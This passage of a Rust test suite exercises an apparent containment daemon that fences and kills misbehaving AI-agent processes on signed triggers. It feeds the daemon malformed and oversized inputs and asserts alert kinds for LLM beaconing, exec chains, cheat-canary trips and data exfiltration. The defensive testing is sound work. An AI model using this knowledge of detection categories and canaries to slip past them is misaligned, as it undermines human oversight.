            std::path::PathBuf::from("/run/bulkhead/custom-trigger.sock")
        );
        assert_eq!(
            cfg.caplock_sock,
            std::path::PathBuf::from("/run/caplock/custom-control.sock")
        );
        assert!(!cfg.bee_shields_enabled);
        assert_eq!(
            cfg.ocsf_export_endpoint.as_deref(),
            Some("https://siem.example/ocsf")
        );

        // Enforce post-disclosure .bee TTL <= 14 days guardrail in Helm TOML!
        let bad_ttl = "[shields]\nmax_ttl_days = 30\n";
        assert!(DaemonConfig::from_toml_str(bad_ttl).is_err());

        // Enforce flat TOML backwards compatibility as well.
        let flat = r#"
mode = "enforce"
trigger_sock = "/tmp/flat-trigger.sock"
caplock_sock = "/tmp/flat-caplock.sock"
max_collateral_ratio = 0.03
"#;
        let flat_cfg = DaemonConfig::from_toml_str(flat).expect("flat toml parses");
        assert_eq!(flat_cfg.mode, DaemonMode::Enforce);
        assert!((flat_cfg.max_collateral_ratio - 0.03).abs() < 1e-9);
        assert_eq!(
            flat_cfg.trigger_sock,
            std::path::PathBuf::from("/tmp/flat-trigger.sock")
        );
    }

    #[tokio::test]
    async fn daemon_bounds_retained_alerts_and_closes_idle_uds_peers() {
        let tmp = TempDir::new().expect("tempdir");
        let trigger_sock = tmp.path().join("idle_trigger.sock");
        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Observe,
            trigger_sock: trigger_sock.clone(),
            uds_idle_timeout_secs: 1,
            max_uds_connections: 2,
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        // 1. Verify stalled UDS peer is cleanly closed after idle timeout (never pins tasks).
        let server = daemon.spawn_trigger_server().expect("spawn server");
        let idle_stream = UnixStream::connect(&trigger_sock).await.expect("connect");
        let mut reader = BufReader::new(idle_stream);
        let res = tokio::time::timeout(
            std::time::Duration::from_secs(3),
            read_ndjson_line_bounded(&mut reader),
        )
        .await
        .expect("server must close idle peer within timeout")
        .expect("clean EOF");
        assert!(res.is_none(), "expected clean EOF from idle timeout");
        server.shutdown().await;

        // 2. Verify alert ring buffer stays strictly bounded under sustained Canary burst.
        let now_ms = now_unix_ms();
        let burst = MAX_RETAINED_ALERTS + 50;
        for i in 0..burst {
            let edge = CausalEdge {
                ts_ns: (now_ms + i as u64).saturating_mul(1_000_000),
                cgroup_id: 42,
                pid_tgid: pack_pid_tgid(8000 + (i as u32 % 16)),
                parent_pid_tgid: pack_pid_tgid(1),
                obj_id: 0xCAFE,
                lineage_epoch: 0x1111_2222_3333_4444,
                taint_c: 0,
                taint_i: TAINT_I_UNTRUSTED,
                op_code: CausalOpCode::Canary.as_u8(),
                flags: 0,
                lineage_flags: 0,
                _reserved: [0; 6],
            };
            let _ = daemon
                .ingest_causal_edge(&edge, &EdgeEnrichment::default(), None)
                .await
                .expect("ingest canary");
        }
        assert_eq!(daemon.recorded_alerts().len(), MAX_RETAINED_ALERTS);
        assert_eq!(
            daemon.emitted_kill_signals().len(),
            MAX_RETAINED_KILL_SIGNALS
        );
        let status = daemon.status_snapshot();
        assert_eq!(status.alerts_recorded, burst as u64);
        assert_eq!(status.kill_signals_generated, burst as u64);
    }

    #[tokio::test]
    async fn uds_concurrent_64_semaphore_cap_and_clean_socket_unlink() {
        let tmp = TempDir::new().expect("tempdir");
        let trigger_sock = tmp.path().join("cap64_trigger.sock");
        let caplock_sk = test_key(0x55);

        // Verify bind_unix_listener refuses to clobber a regular file.
        let regular_file = tmp.path().join("not_a_socket");
        fs::write(&regular_file, b"keep-me").expect("write regular");
        assert!(bind_unix_listener(&regular_file).is_err());
        assert_eq!(fs::read(&regular_file).expect("read"), b"keep-me");

        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            trigger_sock: trigger_sock.clone(),
            caplock_verifying_key: Some(caplock_sk.verifying_key()),
            max_uds_connections: DEFAULT_MAX_UDS_CONNECTIONS, // 64
            uds_idle_timeout_secs: 10,
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        let server = daemon.spawn_trigger_server().expect("spawn server");
        assert!(
            trigger_sock.exists(),
            "socket file must exist while running"
        );

        // Hold all 64 concurrent semaphore slots open simultaneously.
        let mut held_streams = Vec::with_capacity(DEFAULT_MAX_UDS_CONNECTIONS);
        for _ in 0..DEFAULT_MAX_UDS_CONNECTIONS {
            let s = UnixStream::connect(&trigger_sock)
                .await
                .expect("connect within 64 cap");
            held_streams.push(s);
        }
        // Give the accept loop a moment to acquire all 64 permits.
        tokio::time::sleep(std::time::Duration::from_millis(80)).await;

        // 65th..70th concurrent connections exceed the 64-semaphore cap and must be dropped cleanly
        // (returning EOF / connection reset without blocking or crashing the server).
        for _ in 0..6 {
            if let Ok(extra) = UnixStream::connect(&trigger_sock).await {
                let mut reader = BufReader::new(extra);
                let res = tokio::time::timeout(
                    std::time::Duration::from_secs(2),
                    read_ndjson_line_bounded(&mut reader),
                )
                .await
                .expect("capped peer must be closed promptly");
                // Either clean EOF (Ok(None)) or broken pipe / reset Err is expected.
                assert!(matches!(res, Ok(None) | Err(_)));
            }
        }

        // Release all 64 held peers; server must immediately accept and process new valid frames!
        drop(held_streams);
        tokio::time::sleep(std::time::Duration::from_millis(80)).await;

        let trig = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock-proxy-07",
            "0194b8f27c417e20",
            "spiffe://acme.prod/ns/agents/sa/issue-triage",
            pack_pid_tgid(5100),
            ContainmentTriggerReason::CheatCanaryHit,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000002",
            now_unix_ms(),
            &caplock_sk,
        )
        .expect("sign trigger");
        let ack = send_containment_trigger_uds(&trigger_sock, &trig, 5_000)
            .await
            .expect("post-flood valid trigger succeeds");
        assert_eq!(ack.status, "ok");

        // Graceful shutdown MUST unlink the Unix socket file cleanly.
        server.shutdown().await;
        assert!(
            !trigger_sock.exists(),
            "trigger socket must be unlinked on graceful shutdown"
        );
    }

    #[tokio::test]
    async fn uds_rejects_invalid_utf8_empty_line_malformed_json_and_exact_64k_boundary() {
        let tmp = TempDir::new().expect("tempdir");
        let trigger_sock = tmp.path().join("framing_trigger.sock");
        let caplock_sk = test_key(0x55);

        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            trigger_sock: trigger_sock.clone(),
            caplock_verifying_key: Some(caplock_sk.verifying_key()),
            ..DaemonConfig::default()
        })
        .expect("init daemon");
        let server = daemon.spawn_trigger_server().expect("spawn server");

        // 1. Invalid UTF-8 bytes terminated by `\n` -> SCHEMA_ERROR (zero panic)
        {
            let mut s = UnixStream::connect(&trigger_sock).await.expect("connect");
            s.write_all(&[0xff, 0xfe, 0x80, 0xc3, 0x28, b'\n'])
                .await
                .expect("write");
            s.flush().await.expect("flush");
            let mut reader = BufReader::new(s);
            let line = read_ndjson_line_bounded(&mut reader)
                .await
                .expect("read")
                .expect("ack line");
            let ack: UdsAck = NdjsonCodec::decode_frame(&line).expect("decode ack");
            assert_eq!(ack.status, "error");
            assert_eq!(ack.error_code.as_deref(), Some("SCHEMA_ERROR"));
        }

        // 2. Empty `\n` line -> SCHEMA_ERROR
        {
            let mut s = UnixStream::connect(&trigger_sock).await.expect("connect");
            s.write_all(b"\n").await.expect("write");
            s.flush().await.expect("flush");
            let mut reader = BufReader::new(s);
            let line = read_ndjson_line_bounded(&mut reader)
                .await
                .expect("read")
                .expect("ack line");
            let ack: UdsAck = NdjsonCodec::decode_frame(&line).expect("decode ack");
            assert_eq!(ack.status, "error");
            assert_eq!(ack.error_code.as_deref(), Some("SCHEMA_ERROR"));
        }

        // 3. Truncated non-newline frame + half-close -> SCHEMA_ERROR
        {
            let mut s = UnixStream::connect(&trigger_sock).await.expect("connect");
            s.write_all(b"{\"schema\":\"containment_trigger/v1\"")
                .await
                .expect("write");
            s.shutdown().await.expect("shutdown write");
            let mut reader = BufReader::new(s);
            let line = read_ndjson_line_bounded(&mut reader)
                .await
                .expect("read")
                .expect("ack line");
            let ack: UdsAck = NdjsonCodec::decode_frame(&line).expect("decode ack");
            assert_eq!(ack.status, "error");
            assert_eq!(ack.error_code.as_deref(), Some("SCHEMA_ERROR"));
        }

        // 4. Exact 64 KiB (65,536 B including '\n') -> accepted by framing (fails JSON as SCHEMA_ERROR, NOT FRAME_TOO_LARGE)
        {
            let mut s = UnixStream::connect(&trigger_sock).await.expect("connect");
            let mut exact = vec![b' '; MAX_UDS_FRAME_BYTES - 3];
            exact.insert(0, b'{');
            exact.push(b'}');
            exact.push(b'\n');
            assert_eq!(exact.len(), MAX_UDS_FRAME_BYTES);
            s.write_all(&exact).await.expect("write exact 64KiB");
            s.flush().await.expect("flush");
            let mut reader = BufReader::new(s);
            let line = read_ndjson_line_bounded(&mut reader)
                .await
                .expect("read")
                .expect("ack line");
            let ack: UdsAck = NdjsonCodec::decode_frame(&line).expect("decode ack");
            assert_eq!(ack.status, "error");
            assert_eq!(ack.error_code.as_deref(), Some("SCHEMA_ERROR"));
        }

        // 5. 64 KiB + 1 B (65,537 B including '\n') -> FRAME_TOO_LARGE
        {
            let mut s = UnixStream::connect(&trigger_sock).await.expect("connect");
            let mut over = vec![b' '; MAX_UDS_FRAME_BYTES];
            over.push(b'\n');
            assert_eq!(over.len(), MAX_UDS_FRAME_BYTES + 1);
            s.write_all(&over).await.expect("write 64KiB+1");
            s.flush().await.expect("flush");
            let mut reader = BufReader::new(s);
            let line = read_ndjson_line_bounded(&mut reader)
                .await
                .expect("read")
                .expect("ack line");
            let ack: UdsAck = NdjsonCodec::decode_frame(&line).expect("decode ack");
            assert_eq!(ack.status, "error");
            assert_eq!(ack.error_code.as_deref(), Some("FRAME_TOO_LARGE"));
        }

        server.shutdown().await;
    }

    #[tokio::test]
    async fn observe_mode_shadows_triggers_without_fencing_and_missing_caplock_key_fails_closed() {
        let tmp = TempDir::new().expect("tempdir");
        let caplock_sock = tmp.path().join("obs_caplock.sock");
        let caplock_sk = test_key(0x55);

        let (caplock_received, caplock_stop, caplock_handle) =
            spawn_mock_caplock_server(caplock_sock.clone()).await;

        // 1. Missing caplock_verifying_key MUST fail closed with INVALID_SIG
        let unconfigured = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            caplock_verifying_key: None,
            ..DaemonConfig::default()
        })
        .expect("init unconfigured");
        let trig = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock-proxy-07",
            "0194b8f27c417e20",
            "spiffe://acme.prod/ns/agents/sa/issue-triage",
            pack_pid_tgid(4200),
            ContainmentTriggerReason::TaintViolation,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000002",
            now_unix_ms(),
            &caplock_sk,
        )
        .expect("sign");
        let (ack_unconf, exec_unconf) = unconfigured.handle_containment_trigger(trig.clone()).await;
        assert_eq!(ack_unconf.status, "error");
        assert_eq!(ack_unconf.error_code.as_deref(), Some("INVALID_SIG"));
        assert!(exec_unconf.is_none());

        // 2. Observe mode verifies & computes shadow plan without active fencing or live KillSignal dispatch!
        let observe_daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Observe,
            caplock_sock: caplock_sock.clone(),
            caplock_verifying_key: Some(caplock_sk.verifying_key()),
            ..DaemonConfig::default()
        })
        .expect("init observe daemon");
        let (obs_ack, obs_exec) = observe_daemon.handle_containment_trigger(trig).await;
        assert_eq!(obs_ack.status, "ok");
        let exec = obs_exec.expect("shadow plan computed");
        assert_eq!(exec.delivered_kill_signals, 0);
        let snap = observe_daemon.status_snapshot();
        assert_eq!(snap.triggers_handled, 1);
        assert!(snap.soft_fenced_pids.is_empty());
        assert!(snap.fenced_epochs.is_empty());
        assert!(caplock_received.lock().await.is_empty());

        let _ = caplock_stop.send(true);
        let _ = caplock_handle.await;
    }

    #[tokio::test]
    async fn dispatch_kill_signals_does_not_count_rejected_caplock_error_ack_as_delivered() {
        let tmp = TempDir::new().expect("tempdir");
        let rejecting_sock = tmp.path().join("rejecting_caplock.sock");
        let listener = bind_unix_listener(&rejecting_sock).expect("bind");
        let (stop_tx, mut stop_rx) = tokio::sync::watch::channel(false);

        let srv = tokio::spawn(async move {
            loop {
                tokio::select! {
                    res = listener.accept() => {
                        let Ok((stream, _)) = res else { break; };
                        tokio::spawn(async move {
                            let (r, mut w) = stream.into_split();
                            let mut reader = BufReader::new(r);
                            while let Ok(Some(_)) = read_ndjson_line_bounded(&mut reader).await {
                                let ack = UdsAck::error("", "INVALID_SIG", 7);
                                if let Ok(frame) = NdjsonCodec::encode_frame(&ack) {
                                    let _ = w.write_all(&frame).await;
                                    let _ = w.flush().await;
                                }
                            }
                        });
                    }
                    _ = stop_rx.changed() => break,
                }
            }
        });

        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            caplock_sock: rejecting_sock,
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        let canary_edge = CausalEdge {
            ts_ns: now_unix_ms().saturating_mul(1_000_000),
            cgroup_id: 99,
            pid_tgid: pack_pid_tgid(7400),
            parent_pid_tgid: pack_pid_tgid(1),
            obj_id: 0xCAFE,
            lineage_epoch: 0x1111_2222_3333_4444,
            taint_c: 0,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Canary.as_u8(),
            flags: 0,
            lineage_flags: 0,
            _reserved: [0; 6],
        };
        let rep = daemon
            .ingest_causal_edge(&canary_edge, &EdgeEnrichment::default(), None)
            .await
            .expect("ingest");
        assert_eq!(rep.generated_kill_signals.len(), 1);
        assert_eq!(
            rep.delivered_kill_signals, 0,
            "error UdsAck from CAPLOCK must not be counted as delivered"
        );
        assert_eq!(daemon.status_snapshot().kill_signals_delivered, 0);

        let _ = stop_tx.send(true);
        let _ = srv.await;
    }

    #[test]
    fn daemon_config_validation_replay_parser_and_bundle_error_corner_cases() {
        // Malformed TOML & out-of-range fields
        assert!(DaemonConfig::from_toml_str("mode = [broken").is_err());
        assert!(DaemonConfig::from_toml_str("[daemon]\nmax_blast_pct = -0.1\n").is_err());
        assert!(DaemonConfig::from_toml_str("[daemon]\nmax_blast_pct = 100.1\n").is_err());
        assert!(DaemonConfig::from_toml_str("max_collateral_ratio = -0.01\n").is_err());
        assert!(DaemonConfig::from_toml_str("max_collateral_ratio = 1.01\n").is_err());
        assert!(DaemonConfig::from_toml_str("ringbuf_backpressure_pct = 0\n").is_err());
        assert!(DaemonConfig::from_toml_str("ringbuf_backpressure_pct = 101\n").is_err());
        assert!(DaemonConfig::from_toml_str("arena_max_mb = 0\n").is_err());
        assert!(DaemonConfig::from_toml_str("arena_max_mb = 513\n").is_err());
        assert!(DaemonConfig::from_toml_str("[shields]\nmax_ttl_days = 0\n").is_err());
        assert!(DaemonConfig::from_toml_str("[shields]\nmax_ttl_days = 15\n").is_err());
        assert!(DaemonConfig::from_toml_str("[shields]\nauth_cohort_watchdog_ms = 0\n").is_err());
        assert!(DaemonConfig::from_toml_str("[shields]\nauth_cohort_watchdog_ms = 11\n").is_err());
        assert!(
            DaemonConfig::from_toml_str("[shields]\nrequire_auth_cohort_shadow = false\n").is_err()
        );
        assert!(DaemonConfig::from_toml_str("node_spiffe_id = \"   \"\n").is_err());
        assert!(DaemonConfig::from_toml_str("default_target_spiffe_id = \"\"\n").is_err());
        assert!(DaemonConfig::from_toml_str("trigger_sock = \"\"\n").is_err());
        assert!(DaemonConfig::from_toml_str("caplock_sock = \"\"\n").is_err());

        // NaN / Infinity max_blast_pct and max_collateral_ratio
        let mut cfg = DaemonConfig::default();
        assert!(cfg.set_max_blast_pct(f64::NAN).is_err());
        assert!(cfg.set_max_blast_pct(f64::INFINITY).is_err());
        cfg.max_collateral_ratio = f64::NAN;
        assert!(cfg.validate().is_err());
        cfg.max_collateral_ratio = 0.05;
        cfg.max_uds_connections = 0;
        assert!(cfg.validate().is_err());
        cfg.max_uds_connections = 1;
        cfg.uds_timeout_ms = 0;
        assert!(cfg.validate().is_err());
        cfg.uds_timeout_ms = 100;
        cfg.uds_idle_timeout_secs = 0;
        assert!(cfg.validate().is_err());

        // Session key & raw-32B key file loading
        assert!(parse_session_key_hex("deadbeef").is_err());
        assert!(parse_session_key_hex("zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz").is_err());
        assert!(parse_session_key_hex("000102030405060708090a0b0c0d0e0f").is_ok());

        let tmp = TempDir::new().expect("tempdir");
        let raw_sk_file = tmp.path().join("raw.sk");
        let sk = test_key(0x77);
        fs::write(&raw_sk_file, sk.to_bytes()).expect("write raw sk");
        let loaded_sk =
            load_signing_key_from_arg_or_file(raw_sk_file.to_str().expect("utf8"), "raw_sk")
                .expect("load raw 32B sk");
        assert_eq!(loaded_sk.to_bytes(), sk.to_bytes());

        let raw_vk_file = tmp.path().join("raw.vk");
        fs::write(&raw_vk_file, sk.verifying_key().as_bytes()).expect("write raw vk");
        let loaded_vk =
            load_verifying_key_from_arg_or_file(raw_vk_file.to_str().expect("utf8"), "raw_vk")
                .expect("load raw 32B vk");
        assert_eq!(loaded_vk.as_bytes(), sk.verifying_key().as_bytes());

        // Replay edge parser edge cases
        assert!(parse_replay_edges_str("").expect("empty").is_empty());
        assert!(parse_replay_edges_str("# comment only\n\n")
            .expect("comments")
            .is_empty());
        assert!(parse_replay_edges_str("[]")
            .expect("empty json array")
            .is_empty());
        assert!(parse_replay_edges_str("{not-json").is_err());
        assert!(parse_op_code("UNKNOWN_OP").is_err());

        let mut bad_rec = build_27s_breakout_records()[0].clone();
        bad_rec.lineage_epoch_hex = Some("not_hex_epoch".to_owned());
        assert!(bad_rec.to_edge_bundle().is_err());

        // BuildTrustBundle bare statement rejected when ironforge_vk is required
        let stmt = build_sample_build_trust_bundle();
        let stmt_json = serde_json::to_string(&stmt).expect("json");
        assert!(load_build_trust_bundle_str(&stmt_json, None).is_ok());
        assert!(load_build_trust_bundle_str(&stmt_json, Some(&sk.verifying_key())).is_err());

        // Unknown watchdog returns UnknownWatchdog error
        let daemon = BulkheadDaemon::new(DaemonConfig::default()).expect("init");
        let wd_err = daemon.record_watchdog_observation(
            "nonexistent-shield",
            &WatchdogObservation {
                cohort: TrafficCohort::Unauthenticated,
                status_code: 200,
                latency_us: 100,
                blocked_by_shield: false,
                timestamp_ms: now_unix_ms(),
            },
        );
        assert!(matches!(wd_err, Err(DaemonError::UnknownWatchdog(_))));
    }

    async fn send_raw_http(addr: std::net::SocketAddr, request: &[u8]) -> String {
        use tokio::io::AsyncReadExt;
        let mut stream = tokio::net::TcpStream::connect(addr)
            .await
            .expect("connect metrics tcp");
        stream.write_all(request).await.expect("write http req");
        stream.flush().await.expect("flush http req");
        let mut resp = Vec::new();
        stream.read_to_end(&mut resp).await.expect("read http resp");
        String::from_utf8(resp).expect("utf8 http resp")
    }

    #[tokio::test]
    async fn metrics_http_exposes_all_12_prometheus_families_with_valid_exposition() {
        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Observe,
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        // Populate graph, backpressure, alerts, SIEM compression & histogram.
        let now_ms = now_unix_ms();
        for i in 0..20u64 {
            let edge = CausalEdge {
                ts_ns: (now_ms + i).saturating_mul(1_000_000),
                cgroup_id: 42,
                pid_tgid: pack_pid_tgid(5000),
                parent_pid_tgid: pack_pid_tgid(1),
                obj_id: 101,
                lineage_epoch: 0,
                taint_c: 0,
                taint_i: TAINT_I_SIGNED,
                op_code: CausalOpCode::Tls.as_u8(),
                flags: 0,
                lineage_flags: 0,
                _reserved: [0; 6],
            };
            daemon
                .ingest_causal_edge(
                    &edge,
                    &EdgeEnrichment {
                        proc_path: Some("/app/worker".to_owned()),
                        sink_uri: Some("tls://db.internal:5432".to_owned()),
                        matches_baseline: Some(true),
                        ..Default::default()
                    },
                    None,
                )
                .await
                .expect("ingest");
        }
        let _ = daemon.flush_siem_subgraph().expect("flush");
        daemon.set_ringbuf_fill_pct(42);
        daemon.record_mincut_latency_us(19);

        let srv = daemon
            .spawn_metrics_server("127.0.0.1:0".parse().expect("addr"))
            .await
            .expect("spawn metrics");
        let resp = send_raw_http(
            srv.local_addr(),
            b"GET /metrics HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;

        assert!(resp.starts_with("HTTP/1.1 200 OK\r\n"));
        assert!(resp.contains("Content-Type: text/plain; version=0.0.4; charset=utf-8\r\n"));

        for metric in [
            "bulkhead_edges_ingested_total ",
            "bulkhead_graph_nodes ",
            "bulkhead_graph_edges ",
            "bulkhead_graph_arena_bytes ",
            "bulkhead_ringbuf_fill_pct 42",
            "bulkhead_backpressure_throttled_total ",
            "bulkhead_backpressure_pinned_bypassed_total ",
            "bulkhead_mincut_solve_microseconds_bucket{le=\"25\"} 1",
            "bulkhead_mincut_solve_microseconds_bucket{le=\"+Inf\"} 1",
            "bulkhead_mincut_solve_microseconds_sum 19",
            "bulkhead_mincut_solve_microseconds_count 1",
            "bulkhead_siem_compression_ratio ",
            "bulkhead_alerts_total{kind=\"jit_llm_beacon\"} ",
            "bulkhead_alerts_total{kind=\"jit_llm_exec_chain\"} ",
            "bulkhead_alerts_total{kind=\"cheat_canary_trip\"} ",
            "bulkhead_alerts_total{kind=\"actplane_taint_exfil\"} ",
            "bulkhead_kill_signals_total{status=\"generated\"} ",
            "bulkhead_kill_signals_total{status=\"delivered\"} ",
            "bulkhead_active_shields 0",
            "bulkhead_watchdog_disabled 0",
            "bulkhead_process_uptime_seconds ",
        ] {
            assert!(
                resp.contains(metric),
                "missing expected Prometheus line `{metric}` in:\n{resp}"
            );
        }

        srv.shutdown().await;
    }

    #[tokio::test]
    async fn metrics_histogram_buckets_remain_strictly_monotonic_after_mincut() {
        let tmp = TempDir::new().expect("tempdir");
        let caplock_sk = test_key(0x55);
        let node_sk = test_key(0x44);

        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            trigger_sock: tmp.path().join("trigger.sock"),
            caplock_sock: tmp.path().join("caplock-unused.sock"),
            node_signing_key: node_sk,
            caplock_verifying_key: Some(caplock_sk.verifying_key()),
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        // Trigger a real Airlock min-cut + add explicit observations across buckets.
        let trig = ContainmentTriggerV1::new_signed(
            "spiffe://acme.prod/ns/sec/sa/caplock",
            "0194b8f27c417e20",
            "spiffe://acme.prod/ns/agents/sa/triage",
            pack_pid_tgid(8001),
            ContainmentTriggerReason::CheatCanaryHit,
            "sha256:9b12c40000000000000000000000000000000000000000000000000000000002",
            now_unix_ms(),
            &caplock_sk,
        )
        .expect("sign trig");
        let (ack, exec) = daemon.handle_containment_trigger(trig).await;
        assert_eq!(ack.status, "ok");
        assert!(exec.is_some());

        for sample in [10u64, 45, 120, 600, 12_000, 250_000] {
            daemon.record_mincut_latency_us(sample);
        }

        let snap = daemon.metrics_snapshot().mincut_histogram;
        assert_eq!(snap.count, 7);
        assert_eq!(snap.cumulative_buckets[10], snap.count);
        for pair in snap.cumulative_buckets.windows(2) {
            assert!(
                pair[0] <= pair[1],
                "histogram buckets must be monotonically non-decreasing: {:?}",
                snap.cumulative_buckets
            );
        }
        assert!(snap.sum_us >= 10 + 45 + 120 + 600 + 12_000 + 250_000);
    }

    #[tokio::test]
    async fn metrics_watchdog_disabled_gauge_flips_on_authenticated_regression_detach() {
        let node_sk = test_key(0x44);
        let daemon = BulkheadDaemon::new(DaemonConfig {
            mode: DaemonMode::Enforce,
            node_signing_key: node_sk.clone(),
            bee_shields_enabled: true,
            ..DaemonConfig::default()
        })
        .expect("init daemon");

        let spec = BeeStaticTemplateSpec {
            template_version: BEE_TEMPLATE_VERSION_V1.to_owned(),
            is_static_template: true,
            rules: vec![BeeStaticPredicateRule::PayloadMaxLen {
                symbol: "SSL_do_handshake".to_owned(),
                max_bytes: 4096,
            }],
        };
        let mut bee = BeeShieldManifest {
            schema: BEE_MANIFEST_SCHEMA_V1.to_owned(),
            shield_id: "bee-metrics-watchdog-v1".to_owned(),
            cve_id: "CVE-2026-41022".to_owned(),
            kev_catalog_entry: true,
            disclosure_date: "2026-12-18".to_owned(),
            target_purl: "pkg:deb/debian/openssl@3.0.11".to_owned(),
            target_symbols: vec!["SSL_do_handshake".to_owned()],
            target_elf_build_ids: vec![],
            enforcement_backend: BeeBackend::EbpfLsm,
            artifact_path: "shield.template.json".to_owned(),
            artifact_blake3: spec.blake3_digest().expect("digest"),
            predicate_summary: "Bound TLS ClientHello".to_owned(),
            expected_deny_status_codes: vec![400, 403],
            shadow_gate_policy: BeeShadowPolicy {
                min_auth_cohort_samples: 100,
                max_benign_divergence_pct: 0.0,
                max_cpu_overhead_pct: 5.0,
                watchdog_detach_ms: 10,
            },
            issued_at: now_unix_secs().saturating_sub(60),
            expires_at: now_unix_secs() + 14 * 86_400 - 60,
            ttl_days: 14,
            publisher_id: "https://shields.bulkhead.dev/kev-feed".to_owned(),
            sig: String::new(),
        };
        bee.sign(&node_sk).expect("sign bee");
        daemon.register_bee_watchdog(&bee, 3).expect("register wd");

        let before = daemon.metrics_snapshot();
        assert_eq!(before.active_shields, 3);
        assert!(!before.watchdog_disabled);

        // Trigger authentic cohort 5xx regression -> watchdog detaches atomically!
        let now_ms = now_unix_ms();
        let mut detached = false;
        for i in 0..50u64 {
            let v = daemon
                .record_watchdog_observation(
                    &bee.shield_id,
                    &WatchdogObservation {
                        cohort: TrafficCohort::AuthenticatedBenign {
                            spiffe_id: "spiffe://acme.prod/ns/web/sa/checkout".to_owned(),
                            session_id: Some(format!("sess-{i}")),
                        },
                        status_code: 500,
                        latency_us: 2_000,
                        blocked_by_shield: false,
                        timestamp_ms: now_ms + i,
                    },
                )
                .expect("obs");
            if matches!(v, WatchdogVerdict::Detached(_)) {
                detached = true;
                break;
            }
        }
        assert!(detached, "expected watchdog to detach on 5xx regression");

        let after = daemon.metrics_snapshot();
        assert_eq!(after.active_shields, 0);
        assert!(after.watchdog_disabled);
        let text = after.render_prometheus();
        assert!(text.contains("bulkhead_active_shields 0\n"));
        assert!(text.contains("bulkhead_watchdog_disabled 1\n"));
    }

    #[tokio::test]
    async fn metrics_healthz_and_readyz_reflect_readiness_and_shutdown_503() {
        let daemon = BulkheadDaemon::new(DaemonConfig::default()).expect("init daemon");
        let srv = daemon
            .spawn_metrics_server("127.0.0.1:0".parse().expect("addr"))
            .await
            .expect("spawn metrics");

        // Before trigger_sock is bound: /healthz = 200 OK, /readyz = 503 Not Ready!
        let hz = send_raw_http(
            srv.local_addr(),
            b"GET /healthz HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(hz.starts_with("HTTP/1.1 200 OK\r\n"));
        assert!(hz.contains("\"status\":\"ok\""));
        assert!(hz.contains(env!("CARGO_PKG_VERSION")));

        let rz_before = send_raw_http(
            srv.local_addr(),
            b"GET /readyz HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(rz_before.starts_with("HTTP/1.1 503 Service Unavailable\r\n"));
        assert!(rz_before.contains("\"status\":\"not_ready\""));

        // Mark trigger_sock ready -> /readyz flips to 200 OK!
        daemon.set_trigger_sock_ready(true);
        let rz_ready = send_raw_http(
            srv.local_addr(),
            b"GET /readyz HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(rz_ready.starts_with("HTTP/1.1 200 OK\r\n"));
        assert!(rz_ready.contains("\"status\":\"ready\""));

        // Mark shutting down -> /readyz immediately returns 503 for clean K8s rolling drain!
        daemon.mark_shutting_down();
        let rz_drain = send_raw_http(
            srv.local_addr(),
            b"GET /readyz HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(rz_drain.starts_with("HTTP/1.1 503 Service Unavailable\r\n"));

        srv.shutdown().await;
    }

    #[tokio::test]
    async fn metrics_http_hardening_rejects_405_404_431_and_supports_head() {
        let daemon = BulkheadDaemon::new(DaemonConfig::default()).expect("init daemon");
        let srv = daemon
            .spawn_metrics_server("127.0.0.1:0".parse().expect("addr"))
            .await
            .expect("spawn metrics");

        // 1. POST -> 405 Method Not Allowed
        let r405 = send_raw_http(
            srv.local_addr(),
            b"POST /metrics HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 0\r\n\r\n",
        )
        .await;
        assert!(r405.starts_with("HTTP/1.1 405 Method Not Allowed\r\n"));
        assert!(r405.contains("Allow: GET, HEAD\r\n"));

        // 2. Unknown path -> 404 Not Found
        let r404 = send_raw_http(
            srv.local_addr(),
            b"GET /admin/secret HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(r404.starts_with("HTTP/1.1 404 Not Found\r\n"));

        // 3. Oversized headers (>4,096 bytes) -> 431 Request Header Fields Too Large
        let big_hdr = format!(
            "GET /metrics HTTP/1.1\r\nHost: 127.0.0.1\r\nX-Pad: {}\r\n\r\n",
            "A".repeat(MAX_METRICS_REQUEST_BYTES + 256)
        );
        let r431 = send_raw_http(srv.local_addr(), big_hdr.as_bytes()).await;
        assert!(r431.starts_with("HTTP/1.1 431 Request Header Fields Too Large\r\n"));

        // 4. HEAD /metrics -> 200 OK with Content-Length > 0 and empty body
        let rhead = send_raw_http(
            srv.local_addr(),
            b"HEAD /metrics?format=prom HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await;
        assert!(rhead.starts_with("HTTP/1.1 200 OK\r\n"));
        let (_hdrs, body) = rhead.split_once("\r\n\r\n").expect("http split");
        assert!(body.is_empty(), "HEAD response must have an empty body");

        srv.shutdown().await;
    }

    #[tokio::test]
    async fn daemon_serve_binds_both_trigger_uds_and_metrics_http_and_shuts_down_cleanly() {
        let tmp = TempDir::new().expect("tempdir");
        let trigger_sock = tmp.path().join("serve_trigger.sock");
        // Pick an ephemeral free loopback port cleanly.
